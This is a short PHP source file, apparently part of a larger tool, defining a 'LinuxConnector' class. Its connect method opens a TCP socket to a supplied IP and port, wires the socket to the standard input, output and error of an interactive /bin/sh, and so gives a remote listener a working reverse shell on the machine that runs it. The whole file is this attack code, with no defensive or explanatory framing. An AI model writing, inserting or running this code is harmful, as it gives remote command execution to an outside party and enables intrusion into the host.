<?php

declare(strict_types=1);

final class LinuxConnector
{
    public static function connect(string $ip, string $port): void
    {
        $socket = @stream_socket_client('tcp://' . $ip . ':' . $port, $errno, $errstr);
        if ($socket === false) {
            Common::fail(
                "failed to connect to tcp://{$ip}:{$port}: {$errno} {$errstr}",
                101
            );
        }

        Common::configureBinaryStream($socket);

        $descriptors = [
            0 => $socket,
            1 => $socket,
            2 => $socket,
        ];

        $process = @proc_open(['/bin/sh', '-i'], $descriptors, $pipes);
        if (!is_resource($process)) {
            @fclose($socket);
            Common::fail(
                "failed to start shell",
                101
            );
        }

        // Shell owns the socket descriptors; wait for it to exit.
        @proc_close($process);
    }
}
